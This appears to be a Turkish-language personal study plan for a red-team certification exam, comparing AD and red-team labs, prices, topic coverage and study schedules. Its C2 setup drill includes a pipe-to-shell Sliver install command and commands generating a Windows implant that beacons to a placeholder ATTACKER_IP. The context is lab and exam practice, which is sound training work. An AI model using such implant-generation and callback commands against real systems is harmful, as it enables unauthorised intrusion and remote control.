# Harici lab araştırması ve çalışma planı

7 Aralık 2026'da lab kurulumunu duraklatıp harici kaynaklara bakmıştım. Bu dosya o araştırmayı ve çalışma planlarını tutuyor. Fiyatlar Aralık 2026'daki web kaynaklarından, satın almadan önce resmi sayfaya bakmak gerekir. İndirimler dönemsel olabiliyor.

## CRTeamer sınavı hakkında bilinenler

Resmi sayfa ve aday yorumlarından çıkanlar:

- Süre 5 saat. Diğer SecOps sınavları 4 saatken buna bir saat eklenmiş.
- Seviye intermediate. Yaklaşık 2 yıl red team deneyimi öneriliyor.
- Başlangıçta düşük yetkili bir domain kullanıcısı veriliyor. Dikey ve yatay hareketle kritik sistemlere ilerlemek gerekiyor.
- Sınav pratik ve flag tabanlı. VPN ile canlı bir laba bağlanılıyor.
- Geçme notu %60, merit %75.
- AI kullanmak yasak.
- C2 aracında kısıt yok. Aday yorumlarına göre sınav out-of-the-box Kali ile başlıyor, C2'yi sınav içinde kurmak gerekiyor. Zamanın en çok giden kısmı bu.
- Resmi eğitim yok. Bağımsız kaynaklar öneriliyor: ADSecurity, Harmj0y, TrustedSec, HackTricks, ired.team, SpecterOps, TryHackMe Red Team Labs, MITRE ATT&CK.
- Liste fiyatı £250. Kampanya dönemlerinde %90 indirimle £25'e düşebiliyor.

Sınav tek tek makine kırmak değil. Düşük yetkili kullanıcıdan başlayıp hızlı enumeration, privesc, credential, AD, DA ve flag zincirini kurmak gerekiyor. C2 kurulumu ve not alma hızı belirleyici.

## Lab seçenekleri

### Ücretsiz veya kendi altyapın

| Lab | İçerik | Zorluk | Kaynak |
|---|---|---|---|
| GOAD Full | 5 VM, 2 forest, 3 domain. AD enum, Kerberos, ACL, lateral, persistence | Orta-ileri | Ücretsiz, Windows eval 180 gün. https://github.com/Orange-Cyberdefense/GOAD |
| GOAD-Light | 3 VM, 1 forest, 2 domain | Orta | Ücretsiz. https://orange-cyberdefense.github.io/GOAD/labs/GOAD-Light/ |
| MINILAB | 2 VM, DC ve workstation | Başlangıç | Ücretsiz. https://orange-cyberdefense.github.io/GOAD/labs/MINILAB/ |
| SCCM | 4 VM, SCCM ve AD | İleri | Ücretsiz. https://orange-cyberdefense.github.io/GOAD/labs/SCCM/ |
| Ludus | Proxmox üzerinde otomatik AD, GOAD ve ADCS range | Orta | Ücretsiz, kendi donanımın. https://docs.ludus.cloud/ |

Ücretsiz ve tam kontrol sende. GOAD gerçekçi ACL, Kerberos ve GPO yolları içeriyor. Kötü tarafı kurulum ve VM kaynağı istemesi. Kendi labımı kurarken yaşadığım yorgunluğu tekrar yaşayabilirsin.

### Cloud ve hazır lablar

| Platform veya lab | Kapsam | Zorluk | Erişim |
|---|---|---|---|
| TryHackMe Red Teaming path | Red team temelleri, AD, phishing, C2, privesc | Başlangıç-orta | MAX planla tam, Premium'da kısmi, ücretsiz odalar var. https://tryhackme.com/path/outline/redteam |
| HTB Pro Labs Dante | 16 makine. Enum, exploit, lateral, local privesc | Başlangıç | HTB PRO $49/ay veya $490/yıl. https://www.hackthebox.com/hacker/pro-labs/red-team-operator-i |
| HTB Pro Labs P.O.O., XEN, Hades | Küçük AD ortamları | Başlangıç-ileri | HTB PRO |
| HTB Pro Labs RastaLabs | 15 makine. Phishing, OSINT, AV/EDR, persistence, lateral, DA | Orta | HTB PRO. https://www.hackthebox.com/hacker/pro-labs/red-team-operator-ii |
| HTB Pro Labs Offshore, Cybernetics, APTLabs | Büyük kurumsal simülasyonlar | İleri | HTB PRO. https://www.hackthebox.com/hacker/pro-labs |
| Vulnlab Ifrit | 3 domain veya forest. Assumed breach, ADCS, relaying, zayıf AV | Kolay-orta | HTB Pro Labs. https://www.vulnlab.com/main/red-team-labs |
| Vulnlab Wutai | 4 domain veya forest. Credential phishing, spraying, PKI, ESXi, custom backdoor | Orta | HTB Pro Labs |
| Vulnlab Shinra | 3 domain veya forest. EDR, WDAC, AppLocker, CLM, delegation, relay, ADCS, MSSQL | Zor | HTB Pro Labs |
| Vulnlab Shiva | Hybrid AD ve Azure, EDR ve WDAC | Insane | HTB Pro Labs |

HTB PRO 30 Eylül 2026'dan sonra $49/ay veya $490/yıl. VIP+ $25/ay veya $223/yıl. Vulnlab içeriği HTB Pro Labs'a dahil. TryHackMe Red Teaming path 29 Haziran 2026'dan sonra MAX planına geçti. MAX aylık yaklaşık $29-31, yıllık alınca $18-19 civarı. Premium aylık $10.50-17.

### Yapılandırılmış AD ve red team labları

| Lab | Kapsam | Süre ve fiyat | Neye yarıyor |
|---|---|---|---|
| Altered Security CRTP | AD enum, trust, domain privesc, persistence, Kerberos, ACL, SQL trust, defense bypass, Sliver C2 hazır VM | 30 gün $199 indirimli veya $249, 60 gün $303-379, 90 gün $399-499. Bir sınav denemesi | Başlangıç için iyi. AD ve Kerberos bölümlerinin çoğunu kapsıyor. https://www.alteredsecurity.com/adlab |
| Altered Security CRTE | Server 2025, Credential Guard, LAPS, gMSA, dMSA, ADCS, AD Sites, Azure hybrid, JEA, App Allowlisting, MDI/MDE, çok forest | 30 gün $239-299, 60 gün $399-499, 90 gün $559-699. 48 saat sınav | ADCS, delegation, JEA, persistence ve hybrid tarafına en yakın ticari lab. https://www.alteredsecurity.com/redteamlab |
| Altered Security ADCS Lab | ADCS ESC aileleri | Ayrı lab | Sadece ADCS derinleşmesi. https://www.alteredsecurity.com/adcs |
| Cyberwarfare Labs CRTA ve CRTS | Initial access, privesc, AD, pivot | 30 gün, ücretli | Alternatif yapılandırılmış lab. https://cyberwarfare.live/ |
| OffSec PEN-300 | Evasion, AD, lateral, payload | Pahalı ve uzun | CRTeamer'dan sonra ileri seviye. https://www.offsec.com/courses/pen-300/ |

## Sınav konuları hangi labda çalışılır

| Konu | Uygun lablar |
|---|---|
| Red team altyapısı ve OPSEC | HTB RastaLabs, Vulnlab Wutai ve Shinra, CRTP, CRTE |
| Payload geliştirme ve çalıştırma | CRTP, HTB RastaLabs, Vulnlab Shinra, CRTE |
| Initial access | Vulnlab Ifrit, Wutai, HTB RastaLabs, TryHackMe Red Team |
| Local enumeration | GOAD, HTB P.O.O. ve Dante, TryHackMe |
| Windows privesc | GOAD, HTB Dante ve P.O.O., CRTP |
| Credential erişimi | GOAD, CRTP, HTB RastaLabs, Vulnlab |
| Lateral movement | GOAD, HTB Dante ve RastaLabs, Vulnlab |
| AD enumeration | GOAD, CRTP, BloodHound labları |
| Kerberos | GOAD, CRTP, Vulnlab |
| Domain privesc | GOAD, CRTP, Vulnlab Ifrit ve Wutai |
| AD persistence | CRTP, CRTE, GOAD |
| LOLBin ve yerel binary | GOAD, HTB, Vulnlab Shinra |
| PowerShell ve .NET tradecraft | CRTE, Vulnlab Shinra |
| Offensive .NET ve araç modifikasyonu | CRTE, HTB RastaLabs, Vulnlab Shinra |
| Yetki koruma | CRTE, GOAD, Vulnlab |

## Çalışma planları

### 4 haftalık dengeli plan

| Hafta | Odak | Kaynak | Çıktı |
|---|---|---|---|
| 1 | AD temelleri, enum, Kerberoast, AS-REP, ACL | GOAD-Light veya MINILAB, TryHackMe AD odaları | Enum komutları, Kerberoast ve AS-REP notları, ACL yolları |
| 2 | Yapılandırılmış AD ve C2 | CRTP lab, 30 gün | Sliver kurulumu, AD enum ve DA zinciri |
| 3 | Privesc, credential, lateral, persistence | CRTP ve GOAD | Hash, ticket, token, lateral ve persistence notları |
| 4 | Sınav provası | HTB Pro Labs Dante veya Vulnlab Ifrit, ardından 5 saatlik prova | 5 saatte C2'den flaga, zayıf noktalar |

### 10 günlük sınav odaklı plan

| Gün | Konu |
|---|---|
| 1-2 | AD enum, BloodHound, Kerberoast, AS-REP, ACL |
| 3-4 | Windows privesc, SAM, LSASS, DPAPI, PTH, PTT |
| 5-6 | Sliver veya Havoc kurulumu, payload, LNK, ISO, HTA |
| 7-8 | ADCS, delegation, RBCD, GPO abuse, LOLBin, PowerShell ve .NET |
| 9 | 5 saatlik süreli prova |
| 10 | Tekrar, cheat sheet ve zayıf konular |

### Minimum bütçe planı

GOAD-Light, TryHackMe'nin ücretsiz odaları ve kendi labın yeterli. C2 için Sliver veya Havoc ücretsiz. Eksik kalan ADCS, delegation ve JEA konularını CRTE veya Vulnlab Shinra olmadan tam kapatmak zor.

## C2 kurulum provası

Sınav out-of-the-box Kali ile başlıyor. C2'yi sıfırdan kurmak gerekiyor. Hedef 30 dakika içinde çalışan listener ve payload.

Sliver ile:

```bash
curl https://sliver.sh/install | sudo bash
sliver-server
```

Server içinde:

```text
https --lhost ATTACKER_IP --lport 443 --domain C2.DOMAIN.LOCAL
generate --https ATTACKER_IP:443 --os windows --arch amd64 --save /tmp/payload.exe
```

Havoc ve Mythic de ücretsiz. Havoc'ta teamserver ve profil var. Mythic Docker ile çalışıyor.

Prova kontrol listesi:

- Listener ayakta, Kali firewall'ında port açık.
- Payload üretildi, Win11'de çalıştı, beacon geldi.
- `whoami`, `shell`, `upload`, `download` ve `socks` çalışıyor.
- Yeni oturumda 5 dakika içinde tekrar kurabiliyorum.

## Haftalık düzen

2 saat teori ve not, 3 saat lab, 1 saat cheat sheet güncelleme ve haftada bir 5 saatlik süreli prova iyi bir tempo. Her lab sonunda saldırı yolu diyagramı, kullanılan komutlar ve tespit notu çıkar.

## Ücretsiz kaynaklar

- ADSecurity: https://adsecurity.org/
- Harmj0y: https://www.harmj0y.net/blog/
- TrustedSec: https://www.trustedsec.com/
- HackTricks: https://book.hacktricks.xyz/
- ired.team: https://www.ired.team/
- SpecterOps: https://posts.specterops.io/
- MITRE ATT&CK: https://attack.mitre.org/
- LOLBAS: https://lolbas-project.github.io/
- The Hacker Recipes: https://www.thehacker.recipes/
- PayloadsAllTheThings: https://github.com/swisskyrepo/PayloadsAllTheThings
- BloodHound docs: https://bloodhound.readthedocs.io/
- ADCS ESC yazısı: https://posts.specterops.io/certified-pre-owned-d95910965cd2

## Kendi labına dönüş

Kendi labın duruyor. Advanced kısmı sonradan tamamlandı. Harici lablarda öğrendiklerini kendi labında tekrar edebilirsin. Güncel durum ve eksikler `04-advanced-lab-kurulumu.md` ve `05-cozum-anahtari-ve-walkthrough.md` dosyalarında.

## Kaynaklar

- CRTeamer resmi sayfa: https://pentestingexams.com/certifications/professional/certified-red-teamer
- GOAD: https://github.com/Orange-Cyberdefense/GOAD
- GOAD dokümantasyon: https://orange-cyberdefense.github.io/GOAD/
- HTB Pro Labs: https://www.hackthebox.com/hacker/pro-labs
- HTB PRO duyurusu: https://www.hackthebox.com/blog/htb-pro-plan-announcement
- Vulnlab: https://www.vulnlab.com/main/red-team-labs
- Vulnlab'ın HTB'ye taşınması: https://roadmap.hackthebox.com/changelog/more-hands-on-practice-with-vulnlab-labs-coming-to-htb
- Altered Security CRTP: https://www.alteredsecurity.com/adlab
- Altered Security CRTE: https://www.alteredsecurity.com/redteamlab
- TryHackMe Red Team path: https://tryhackme.com/path/outline/redteam
- TryHackMe fiyat karşılaştırması: https://tryhackme.com/resources/blog/cyber-security-training-subscriptions-compared-cost-features-roi-2026
- Ludus: https://docs.ludus.cloud/
